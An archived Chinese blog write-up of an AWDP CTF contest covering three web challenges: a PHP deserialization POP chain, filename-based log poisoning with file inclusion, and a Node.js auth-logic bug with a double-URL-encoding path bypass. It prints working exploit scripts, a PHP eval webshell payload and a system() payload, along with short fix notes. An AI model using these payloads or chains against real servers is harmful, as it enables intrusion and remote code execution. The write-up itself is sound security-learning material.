---
title: 2025领航杯-awdp
author: luo-kaihong
blog_name: zhizuijimi
blog_url: https://luo-kaihong.github.io/
source_url: https://luo-kaihong.github.io/p/2025%E9%A2%86%E8%88%AA%E6%9D%AF-awdp
published_at: '2025-12-12'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- emo
summary: ez_php 先看哪可以执行命令，utils下找到FileWriter类可以写马，但是要调用__toString魔术\n1 2 3 4 5 6 7 8 9 10 <?php class FileWriter { public
  $path; public $content; public function __toStr...
license: 版权归原作者所有
content_hash: sha256:7e25b79ee573c69bc319f036ffcc009d014abab2675d97285ffb1df563095538
---

> **原文标题**：2025领航杯-awdp
> **作者 / 博客**：luo-kaihong（[zhizuijimi](https://luo-kaihong.github.io/)）
> **原文链接**：<https://luo-kaihong.github.io/p/2025%E9%A2%86%E8%88%AA%E6%9D%AF-awdp>
> **发布日期**：2025-12-12 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

---

## ez_php

先看哪可以执行命令，utils下找到FileWriter类可以写马，但是要调用__toString魔术

```
<?php
class FileWriter {
    public $path;
    public $content;

    public function __toString() {
        file_put_contents($this->path, $this->content);
        return "PDF Export Complete".$this->path;
    }
}
```

controllers下ExportController有反序列化

```
<?php
require_once "app/models/Report.php";
require_once "app/services/Template.php";
require_once "app/services/PDFEngine.php";
require_once "app/services/Logger.php";
require_once "app/utils/FileWriter.php";
require_once "app/utils/CacheCleaner.php";
require_once "app/utils/Debugger.php";

class ExportController {
    public function handle() {
        $type = $_GET['type'] ?? "json";

        if ($type === "pdf") {
            $cookie = $_COOKIE['session_cache'] ?? "";

            if (!empty($cookie)) {
                $data = base64_decode($cookie);

                // $data   = openssl_decrypt($cookie, "AES-128-ECB", "secretkey", OPENSSL_RAW_DATA);

                if ($data !== false) {
                    $obj = @unserialize($data);
                } else {
                    $obj = false;
                }

                if ($obj instanceof Template) {
                    echo $obj->render();
                } else {
                    echo "Invalid report format";
                }
            } else {
                echo "No session cache";
            }
        } elseif ($type === "json") {
            $id     = $_GET['id'] ?? 1;
            $report = Report::find($id);

            if ($report) {
                echo json_encode($report->toArray());
            } else {
                echo json_encode(["error" => "Report not found"]);
            }
        } else {
            echo "Unsupported export type";
        }
    }
}
```

然后在services下发现了 Logger 类有destruct

```
<?php

class Logger {
    public $msg;
    function __destruct() {
        error_log("LOG: ".$this->msg);
    }
}
```

这也是pop的头链，刚好`error_log("LOG: ".$this->msg);`会将$this->msg当作字符处理，可以触发__toString魔术，所以链子写完

```
ExportController->Logger->FileWriter
```

所以exp是

```
<?php

class Logger
{
    public $msg;
    function __destruct()
    {
        error_log("LOG: " . $this->msg);
    }
}
class FileWriter
{
    public $path;
    public $content;

    public function __toString()
    {
        file_put_contents($this->path, $this->content);
        return "PDF Export Complete" . $this->path;
    }
}

$a = new Logger();
$a->msg = new FileWriter();
$a->msg->path = "D:\phpStudy\PHPTutorial\WWW\shell.php";	#由于是phpstudy搭的，所以路径改一下
$a->msg->content = "<?php eval(\$_POST[1]); ?>";
echo base64_encode(serialize($a));
```

然后找是调用了`ExportController`,Router.php里面实例化调用了

```
public function dispatch() {
        $uri = $_SERVER['REQUEST_URI'] ?? '';
        $queryStringPos = strpos($uri, '?');
        if ($queryStringPos !== false) {
            $uri = substr($uri, 0, $queryStringPos);
        }

        $uri = rtrim($uri, '/');#从字符串的末尾（右侧）移除指定的字符/

        switch (true) {
            case $uri === '/' || $uri === '':
                require "app/views/home.php";
                break;

            case $uri === '/report' || $uri === '/report/list' || strpos($uri, '/report/') === 0:
                require_once "app/controllers/ReportController.php";
                $controller = new ReportController();
                if (isset($_GET['id']) && !empty($_GET['id'])) {
                    $controller->detail();
                } else {
                    $controller->index();
                }
                break;

            case $uri === '/export' || strpos($uri, '/export/') === 0:
                require_once "app/controllers/ExportController.php";
                $controller = new ExportController();
                $controller->handle();
                break;

            default:
                http_response_code(404);
                echo "404 Not Found";
                break;
        }
    }
```

但是要满足路由是/export才调用ExportController.php，然后index.php调用了Router.php

```
<?php

session_start();

require_once 'app/core/Router.php';

$router = new Router();

$router->dispatch();
```

所以只需要在export路由打如下，发现shell.php写进去了

![image-20251214215056426](./images/01.webp)

```
修改就是改$data   = openssl_decrypt($cookie, "AES-128-ECB", "secretkey", OPENSSL_RAW_DATA);攻击者不知道密钥 (secretkey) 就无法伪造有效的序列化数据，也就无法触发漏洞。
```

点评：

此题本题搭建需要自己写一个.htaccess配置

```
Options +FollowSymLinks +Indexes
DirectoryIndex index.php

<IfModule mod_authz_core.c>
    Require all granted
</IfModule>
<IfModule !mod_authz_core.c>
    Order allow,deny
    Allow from all
</IfModule>

RewriteEngine On

RewriteCond %{REQUEST_FILENAME} -f [OR]
RewriteCond %{REQUEST_FILENAME} -d
RewriteRule ^ - [L]

RewriteRule ^ index.php [L]
```

为什么？因为`RewriteRule ^ index.php`这就告诉服务器：不管用户请求什么路径（只要不是真实存在的文件），统统把请求交给index.php 处理。所以 /export但服务器实际执行的文件是 index.php，这就到了我们的链子，这也解决了我开始为啥本地访问/export会404的问题，也解决了我疑惑–为啥访问/eport路由才能进入ExportController.php，但是我不是要访问/index.php路由才能到Router.php调用ExportController.php。

## ez_blog

### 考点：文件名写马

漏洞点应该是users.php,可以包含upload.log,而这个可控

```
<?php
if (isset($_GET['action']) && $_GET['action'] === 'viewlog') {
    $logfile = __DIR__ . "/../upload.log";
    if (file_exists($logfile)) {
        include($logfile);
    } else {
        echo "暂无日志";
    }
}
?>
```

可控upload.php

```
<?php
session_start();

function checkFileNameLength($name)
{
    return strlen($name) <= 25;
}

function checkFileExtension($ext, $allowed)
{
    return in_array($ext, $allowed);
}

function isBlacklisted($name, $blacklist)
{
    foreach ($blacklist as $bad) {
        if (stripos($name, $bad) !== false)
            return true;
    }
    return false;
}

function verifyToken($filename, $filesize, $ts, $token, $secret)
{
    $realToken = sha1($filename . $filesize . $ts . $secret);
    return hash_equals($realToken, $token);
}

function detectMime($tmp)
{
    $finfo = finfo_open(FILEINFO_MIME_TYPE);
    $mime = finfo_file($finfo, $tmp);
    finfo_close($finfo);
    return $mime;
}

function isValidImage($tmp)
{
    if (!@getimagesize($tmp))
        return false;
    return strpos(detectMime($tmp), "image/") === 0;
}

function saveFile($tmp, $dir)
{
    if (!file_exists($dir))
        mkdir($dir, 0755, true);
    $newName = sha1_file($tmp) . ".safe";
    $savePath = $dir . $newName;
    move_uploaded_file($tmp, $savePath);
    return $savePath;
}

function writeLog($filename, $filesize, $mime, $savePath)
{
    $logline = sprintf(
        "[%s] 上传文件: %s (%d bytes) MIME=%s 保存路径=%s\n",
        date("Y-m-d H:i:s"),
        $filename,
        $filesize,
        $mime,
        $savePath
    );
    file_put_contents(__DIR__ . "/upload.log", $logline, FILE_APPEND);
}

function updateStats($filesize)
{
    $statsFile = __DIR__ . "/stats.log";
    $stats = @file_get_contents($statsFile);
    list($count, $totalSize) = $stats ? explode(",", $stats) : [0, 0];
    $count = (int) $count + 1;
    $totalSize = (int) $totalSize + $filesize;
    file_put_contents($statsFile, "$count,$totalSize");
}

function simulateProgress()
{
    for ($i = 0; $i <= 100; $i += 25)
        usleep(10000);
}

function fakeVirusScan($tmp)
{
    $content = @file_get_contents($tmp);
    return strpos($content, "eval(") === false;
}

function generateThumbnail($tmp, $ext)
{
    if ($ext === "jpg" && function_exists("imagecreatefromjpeg")) {
        $img = @imagecreatefromjpeg($tmp);
        if ($img) {
            $thumb = imagescale($img, 50, 50);
            imagedestroy($thumb);
            imagedestroy($img);
        }
    }
}

function checkUserRole()
{
    return true;
}

function calculateEntropy($tmp)
{
    $data = @file_get_contents($tmp);
    if (!$data)
        return 0;
    $h = 0;
    $len = strlen($data);
    foreach (count_chars($data, 1) as $count) {
        $p = $count / $len;
        $h -= $p * log($p, 2);
    }
    return $h;
}

$file = $_FILES['file'] ?? null;
$user_token = $_POST['token'] ?? '';
$user_ts = $_POST['ts'] ?? '';
if (!$file)
    die("没有文件上传");

$filename = basename($file['name']);
$filesize = $file['size'];
$tmp = $file['tmp_name'];
$secret = "secret_key";
$allowed_ext = ["jpg", "jpeg", "png", "gif"];
$max_size = 5 * 1024 * 1024;

if ($filesize > $max_size)
    die("文件太大");
if (!checkFileNameLength($filename))
    die("文件名过长");

$ext = strtolower(pathinfo($filename, PATHINFO_EXTENSION));
if (!checkFileExtension($ext, $allowed_ext))
    die("不支持的文件类型");
if (isBlacklisted($filename, ["php", "phtml", "phar", "asp", "jsp"]))
    die("文件名不合法");
if (!verifyToken($filename, $filesize, $user_ts, $user_token, $secret))
    die("token error");
if (!isValidImage($tmp))
    die("文件内容不是合法图片");
if (!fakeVirusScan($tmp))
    die("检测到潜在风险");

$mime = detectMime($tmp);
$savePath = saveFile($tmp, __DIR__ . "/uploads/");

writeLog($filename, $filesize, $mime, $savePath);
updateStats($filesize);
simulateProgress();
generateThumbnail($tmp, $ext);
checkUserRole();
calculateEntropy($tmp);

echo "上传成功！";
```

发现，我们可以控制filename写恶意命令进upload.log，也就是文件名写马

```
function writeLog($filename, $filesize, $mime, $savePath)
{
    $logline = sprintf(
        "[%s] 上传文件: %s (%d bytes) MIME=%s 保存路径=%s\n",
        date("Y-m-d H:i:s"),
        $filename,
        $filesize,
        $mime,
        $savePath
    );
    file_put_contents(__DIR__ . "/upload.log", $logline, FILE_APPEND);
}
```

这两行注意一下

```
if (!verifyToken($filename, $filesize, $user_ts, $user_token, $secret))
    die("token error");
if (!isValidImage($tmp))
    die("文件内容不是合法图片");
```

token检测写个代码过（除了filesize可控参数，filesize我们可以看上传文件的属性得到）

```
<?php
$filename = "<?=system('dir');?>.jpg";
$filesize = 670;
$ts = 1;
$secret = "secret_key";
$realToken = sha1($filename . $filesize . $ts . $secret);
echo $realToken;
```

`isValidImage`怎么过？看代码，要上传一个真实的图片

```
function detectMime($tmp)//检查MIME类型
{
    $finfo = finfo_open(FILEINFO_MIME_TYPE);
    $mime = finfo_file($finfo, $tmp);
    finfo_close($finfo);
    return $mime;
}

function isValidImage($tmp)
{
    if (!@getimagesize($tmp))
        return false;
    return strpos(detectMime($tmp), "image/") === 0;
}
```

最后得到

![image-20251215221439096](./images/02.webp)

![image-20251215221459358](./images/03.webp)

解决，防御的话文件名过滤<与?差不多。

点评：

```
这题当傻子了，因为代码没给login.php我说咋登入不了，进入不到login.php,是直接将session移除了，自己写个上传文件的表单，后面发现users.php有上传文件的点，不过值得肯定是，这题的代码漏洞过程基本手动挖掘，卡在getimagesize()了一会，其是检测文件是否是图片，得上传真实图片
```

## node

这个js代码2个逻辑漏洞

```
const express = require('express');
const cookieParser = require('cookie-parser');
const multer = require('multer');
const fs = require('fs');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.urlencoded({ extended: false }));
app.use(cookieParser(process.env.COOKIE_SECRET || 'ctf_secret_where'));

const CACHE = {
  users: {

  }
};

app.set('view engine', 'ejs');
app.use(express.static('public'));
app.use(express.urlencoded({ extended: true }));

function waf(username) {
  return String(username || '').replace(/[\{\}%()_]/g, '');
}

function getUsername(req) {
  return req.signedCookies && req.signedCookies.username ? req.signedCookies.username : '';
}
function isLogin(req) {
  return req.signedCookies && req.signedCookies.logged === '1';
}

const storage = multer.diskStorage({
  destination: (req, file, cb) => {
    const user = getUsername(req) || 'anonymous';
    const dir = path.join(__dirname, 'media', user);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    cb(null, dir);
  },
  filename: (req, file, cb) => {
    cb(null, file.originalname);
  }
});
const upload = multer({ storage });

const adminDir = path.join(__dirname, 'media', 'admin');
if (!fs.existsSync(adminDir)) fs.mkdirSync(adminDir, { recursive: true });

app.post('/admin', (req, res) => {
  if (!isLogin(req) && getUsername(req) !== 'admin') {
    return res.redirect('/');
  }

  const filepathRaw = String(req.body.filepath || '');

  for (const bc of ['.','/', '*']) {
    if (filepathRaw.includes(bc)) {
      return res.send('no no no');
    }
  }

  let filepath;
  try {
    filepath = decodeURIComponent(filepathRaw);
  } catch (e) {
    return res.status(400).send('bad encoding');
  }

  try {
    const full = path.resolve(filepath);

    if (!fs.existsSync(full) || !fs.statSync(full).isFile()) {
      return res.status(404).send('file not found');
    }
    return res.download(full, path.basename(full));
  } catch (e) {
    return res.status(500).send('error');
  }
});

app.get('/download', (req, res) => {
  if (!isLogin(req)) return res.redirect('/login');
  const user = getUsername(req);
  const dir = path.join(__dirname, 'media', user);
  let dirs = [];
  try {
    dirs = fs.existsSync(dir) ? fs.readdirSync(dir) : [];
  } catch (e) {
    dirs = [];
  }
  // render download.ejs with dirs
  return res.render('download', { username: user, dirs, message: null });
});

app.post('/download', (req, res) => {
    if (!isLogin(req)) return res.redirect('/login');

    const user = getUsername(req);
    const filename = String(req.body.filename || '').trim();
    const userDir = path.join(__dirname, 'media', user);

    // 读取用户目录文件列表（用于渲染页面）
    const dirs = fs.existsSync(userDir) ? fs.readdirSync(userDir) : [];

    // 空名处理
    if (!filename) {
      return res.render('download', { username: user, dirs, message: '请选择要下载的文件' });
    }

    try {
      // 解析目标绝对路径
      const target = path.resolve(userDir, filename);
      const rel = path.relative(userDir, target);
      const inUserDir = (rel === '' || (!rel.startsWith('..') && !path.isAbsolute(rel)));

      const basename = path.basename(target).toLowerCase();
      if (basename.includes('flag')) {
        return res.render('download', { username: user, dirs, message: '该文件禁止下载' });
      }

      if (!inUserDir) {
        return res.render('download', { username: user, dirs, message: '无法下载该文件（路径非法）' });
      }

      if (!fs.existsSync(target) || !fs.statSync(target).isFile()) {
        return res.render('download', { username: user, dirs, message: '无法下载该文件' });
      }
      return res.download(target, path.basename(target));
    } catch (err) {
      console.error('download error:', err);
      return res.render('download', { username: user, dirs, message: '下载失败（服务器错误）' });
    }
  });

app.get('/', (req, res) => res.redirect('/index'));
app.get('/index', (req, res) => {
  const username = (!req.session || !req.session.username) ? 'visitor' : req.session.username;
  return res.render('index', { username: getUsername(req), message: null });
});

app.get('/register', (req, res) => {
    return res.render('register', { username: getUsername(req), message: null });
});
app.post('/register', (req, res) => {
  let username = String(req.body.username || '');
  let password = String(req.body.password || '');

  username = waf(username);
  if (username in CACHE.users) {
    return res.render('register', { username: getUsername(req), message: '用户已存在 ' });
  } else {
    CACHE.users[username] = password;
    const dir = path.join(__dirname, 'media', username);
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
    return res.render('login', { username: getUsername(req), message: '注册成功，请登录' });
  }
});

app.get('/login', (req, res) => {
    return res.render('login', { username: getUsername(req), message: null });
});
app.post('/login', (req, res) => {
  const username = String(req.body.username || '');
  const password = String(req.body.password || '');
  if (username in CACHE.users && CACHE.users[username] === password) {
    res.cookie('username', username, { signed: true });
    res.cookie('logged', '1', { signed: true });
    return res.render('upload', { username: getUsername(req), message: '登录成功' });
  } else {
    return res.render('login', { username: getUsername(req), message: '用户名或密码错误' });
  }
});

app.get('/logout', (req, res) => {
  if (req.session) {
    return req.session.destroy(err => {
      try { res.clearCookie('connect.sid'); } catch(e) {}
      try { res.clearCookie('username'); } catch(e) {}
      try { res.clearCookie('logged'); } catch(e) {}
      return res.redirect('/');
    });
  }

  try { res.clearCookie('username'); } catch (e) {}
  try { res.clearCookie('logged'); } catch (e) {}

  return res.redirect('/');
});

app.get('/upload', (req, res) => {
  if (!isLogin(req)) return res.redirect('/login');
  return res.render('upload', { username: getUsername(req), message: null });
});
app.post('/upload', upload.single('file'), (req, res) => {
  if (!isLogin(req)) return res.redirect('/login');
  if (req.file) {
    return res.render('upload', { username: getUsername(req), message: '文件上传成功' });
  } else {
    return res.render('upload', { username: getUsername(req), message: '上传失败' });
  }
  try {
    // multer 已保存文件
    return res.json({ code: 200 });
  } catch (e) {
    return res.json({ code: 500 });
  }
});

app.use((req, res) => {
    res.status(404).render('index', { username: getUsername(req), message: '页面不存在' });
  });
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
```

第一个漏洞在

```
app.post('/admin', (req, res) => {
  if (!isLogin(req) && getUsername(req) !== 'admin') {
    return res.redirect('/');
  }
});
```

这个代码意思是如果（没登录）且（用户名不是admin），则拒绝访问，应该改成||，第二个漏洞是这

```
const filepathRaw = String(req.body.filepath || '');

  // 1. 黑名单检查
  for (const bc of ['.','/', '*']) {
    if (filepathRaw.includes(bc)) {
      return res.send('no no no');
    }
  }

  let filepath;
  try {
    // 2. URL 解码
    filepath = decodeURIComponent(filepathRaw);
  } catch (e) { ... }

  try {
    const full = path.resolve(filepath);
    // ...
    return res.download(full, path.basename(full));
```

先waf检测，再url解码，这样等于没waf，直接双url编码即可绕过

## adlogin
